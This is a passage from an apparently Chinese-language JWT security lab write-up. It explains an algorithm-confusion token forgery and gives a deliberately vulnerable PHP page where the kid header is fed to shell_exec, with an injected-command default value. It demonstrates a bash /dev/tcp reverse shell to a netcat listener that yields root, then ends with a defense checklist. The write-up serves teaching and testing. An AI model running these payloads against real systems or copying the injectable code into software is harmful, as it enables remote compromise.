由于有漏洞的代码逻辑，服务器决定使用HMAC方式来验证签名。

服务器获取用于验证的“密钥”。根据逻辑，它可能会：

- 直接使用那个固定的、公开的 **RS256公钥** 作为HMAC的密钥。
- 或者根据被注入的 `kid` 参数，定位到公钥文件并将其内容作为HMAC密钥。

服务器使用这个“密钥”（公钥）和HS256算法，对收到的头部和载荷重新计算签名。

服务器将计算出的签名与JWT中附带的签名进行比对。

**因为两者都是用同一个密钥（公钥）和HS256算法生成的，所以签名匹配，验证通过！**

> 至此，攻击者成功伪造了一个被服务器认为是合法的、高权限的JWT。

```php
<?php
// kid_rce.php - 修复语法错误版本
error_reporting(E_ALL);
ini_set('display_errors', 1);

require_once 'jwt_utils.php';

session_start();

// 从请求中获取JWT
$jwt = '';
if (isset($_SESSION['jwt'])) {
    $jwt = $_SESSION['jwt'];
} elseif (isset($_COOKIE['auth_token'])) {
    $jwt = $_COOKIE['auth_token'];
} elseif (isset($_GET['token'])) {
    $jwt = $_GET['token'];
}

// 如果没有令牌，生成一个演示令牌
if (!$jwt) {
    $payload = array(
        'user_id' => 999,
        'username' => 'guest',
        'role' => 'guest',
        'iat' => time(),
        'exp' => time() + 3600
    );
    $jwt = JWTUtils::generate_jwt($payload);
    $_SESSION['jwt'] = $jwt;
}

// 🚨 存在漏洞的KID处理函数 - 命令注入
function get_secret_from_kid($kid) {
    // 默认密钥
    $default_secret = 'weak_secret_key_123';
    
    // 🚨 漏洞：未过滤直接拼接命令
    if ($kid == "dynamic_key") {
        // 模拟动态获取密钥
        $output = shell_exec("echo 'dynamic_secret_123'");
        return trim($output);
    } 
    elseif (strpos($kid, 'file_') === 0) {
        // 文件读取 - 路径遍历
        $filename = str_replace('file_', '', $kid);
        $output = shell_exec("cat /tmp/" . $filename . " 2>/dev/null");
        return trim($output) ?: $default_secret;
    }
    elseif ($kid == "generate_key") {
        // 生成密钥 - 命令注入点！
        $output = shell_exec("openssl rand -base64 16 2>/dev/null");
        return trim($output) ?: $default_secret;
    }
    else {
        // 其他KID直接执行命令！🚨 RCE漏洞
        $output = shell_exec("echo 'kid_" . $kid . "' | md5sum | cut -d' ' -f1");
        return trim($output) ?: $default_secret;
    }
}

// 处理表单提交的命令注入
$command_result = '';
if (isset($_POST['execute_command']) && isset($_POST['kid'])) {
    $kid = $_POST['kid'];
    $command_result = get_secret_from_kid($kid);
}

// 解码当前JWT显示信息
$current_username = 'guest';
$current_role = 'guest';
$current_kid = 'default';

if ($jwt) {
    $parts = explode('.', $jwt);
    if (count($parts) === 3) {
        try {
            $header_json = JWTUtils::base64url_decode($parts[0]);
            $payload_json = JWTUtils::base64url_decode($parts[1]);
            
            $header = json_decode($header_json, true);
            $payload = json_decode($payload_json, true);
            
            if ($header) {
                $current_kid = isset($header['kid']) ? $header['kid'] : 'default';
            }
            if ($payload) {
                $current_username = isset($payload['username']) ? $payload['username'] : 'guest';
                $current_role = isset($payload['role']) ? $payload['role'] : 'guest';
            }
        } catch (Exception $e) {
            // 忽略解码错误
        }
    }
}
?>
<!DOCTYPE html>
<html>
<head>
    <title>KID注入RCE演示</title>
    <style>
        body { font-family: Arial, sans-serif; max-width: 1000px; margin: 0 auto; padding: 20px; }
        .vulnerable { background: #fff3cd; padding: 20px; border: 2px dashed #ffc107; margin: 20px 0; }
        .exploit { background: #f8d7da; padding: 15px; margin: 10px 0; }
        .success { background: #d1ecf1; padding: 15px; margin: 10px 0; }
        pre { background: #f8f9fa; padding: 10px; border: 1px solid #ddd; overflow-x: auto; }
        code { background: #e9ecef; padding: 2px 4px; border-radius: 3px; }
        input[type="text"] { width: 70%; padding: 8px; margin: 5px 0; }
        button { padding: 8px 15px; background: #dc3545; color: white; border: none; cursor: pointer; }
    </style>
</head>
<body>
    <h1>💀 KID注入RCE漏洞演示</h1>
    
    <div class="vulnerable">
        <h2>🔍 当前JWT信息</h2>
        <p><strong>用户:</strong> <?php echo htmlspecialchars($current_username); ?></p>
        <p><strong>角色:</strong> <?php echo htmlspecialchars($current_role); ?></p>
        <p><strong>当前KID:</strong> <code><?php echo htmlspecialchars($current_kid); ?></code></p>
        <p><strong>当前令牌:</strong> </p>
        <pre><?php echo htmlspecialchars($jwt); ?></pre>
    </div>

    <div class="exploit">
        <h2>🎯 KID命令注入攻击</h2>
        
        <form method="POST">
            <input type="hidden" name="execute_command" value="1">
            <label><strong>恶意KID参数（命令注入）:</strong></label><br>
            <input type="text" name="kid" value='generate_key; whoami; id; pwd' 
                   placeholder="输入恶意KID实现命令注入">
            <button type="submit">执行命令</button>
        </form>
        
        <?php if ($command_result): ?>
        <div class="success">
            <h4>命令执行结果:</h4>
            <pre><?php echo htmlspecialchars($command_result); ?></pre>
        </div>
        <?php endif; ?>
    </div>
</body>
</html>
```

![1764334292372](images/1764334292372.png)

> Kali监听1234端口

```bash
nc -lvp 1234
```

![1764334348045](images/1764334348045.png)

> Payload

```bash
bash -i >& /dev/tcp/10.0.0.104/1234 0>&1
```

> 反弹shell成功

![1764334532959](images/1764334532959.png)

```bash
┌──(root㉿jarway)-[~]
└─# nc -lvp 1234 
listening on [any] 1234 ...
10.0.0.222: inverse host lookup failed: Unknown host
connect to [10.0.0.104] from (UNKNOWN) [10.0.0.222] 43872
root@jarway-virtual-machine:/var/www/html/jwt_test# 
```

---

# **· JWT防御**

> 签名验证安全

- **使用强算法**：强制使用 HS256、RS256 等安全算法，禁止 `none` 算法
- **密钥管理**：使用足够长度的强密钥，定期轮换
- **验证签名**：始终验证 JWT 签名，拒绝无效签名

> 令牌生命周期管理

- **短期有效期**：访问令牌设置短过期时间（15-30分钟）
- **刷新令牌**：使用长期刷新令牌+短期访问令牌机制
- **黑名单机制**：实现令牌撤销功能，将退出/注销的令牌加入黑名单

> 数据安全

- **避免敏感信息**：不在 JWT payload 中存储密码、密钥等敏感数据
- **最小化声明**：只包含必要的用户信息
- **加密敏感数据**：必要时对 payload 进行加密（JWE）

> 传输安全

- **HTTPS 强制**：始终通过 HTTPS 传输 JWT
- **安全存储**：
  - 前端使用 HttpOnly Cookie 存储
  - 避免 localStorage（防 XSS）
  - 移动端使用安全存储
- **CSRF 防护**：使用 SameSite Cookie 和 CSRF token

> 验证完整性

- **验证所有声明**：检查 `iss`（签发者）、`aud`（受众）、`exp`（过期时间）、`nbf`（生效时间）
- **白名单验证**：验证算法、签发者等在预定义白名单内
- **上下文验证**：结合 IP、User-Agent 等上下文信息验证令